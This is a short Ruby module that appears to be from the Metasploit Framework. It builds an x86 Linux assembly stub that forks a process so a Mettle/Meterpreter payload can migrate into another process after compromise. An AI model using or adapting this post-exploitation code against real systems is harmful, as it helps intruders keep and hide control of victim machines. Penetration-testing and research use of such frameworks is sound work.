# -*- coding: binary -*-
# frozen_string_literal: true

module Msf
  # Payload that supports migration on x86.
  module Payload::Linux::X86::Migrate
    # @param info [Hash] Payload metadata
    # @return [void]
    def initialize(info = {})
      super(
        update_info(
          info,
          'Name' => 'Linux Migration (x86)',
          'Description' => 'Migration stub x86',
          'Author' => ['Rapid7'],
          'License' => MSF_LICENSE,
          'Platform' => 'linux',
          'Arch' => ARCH_X86
        )
      )
    end

    #
    # Constructs the migrate stub on the fly.
    # @param opts [Hash] Transport stub options, including the process image
    # @return [String] Assembled migration stub
    #
    def generate(opts = {})
      # eax - payload address
      # ebx - pid of the current Mettle process
      # ecx - file descriptor of the current transport
      # edx - address of the child readiness/release pipe descriptors
      asm = %(
      push edx
      push eax
      push ecx
      push ebx
      mov eax, 2
      int 0x80                 ; fork()
      test eax, eax
      jz migrate_child
      int 3                    ; let the injector restore and resume the target

    migrate_child:
      #{generate_migrate(opts)}
    )

      Metasm::Shellcode.assemble(Metasm::X86.new, asm).encode_string
    end
  end
end
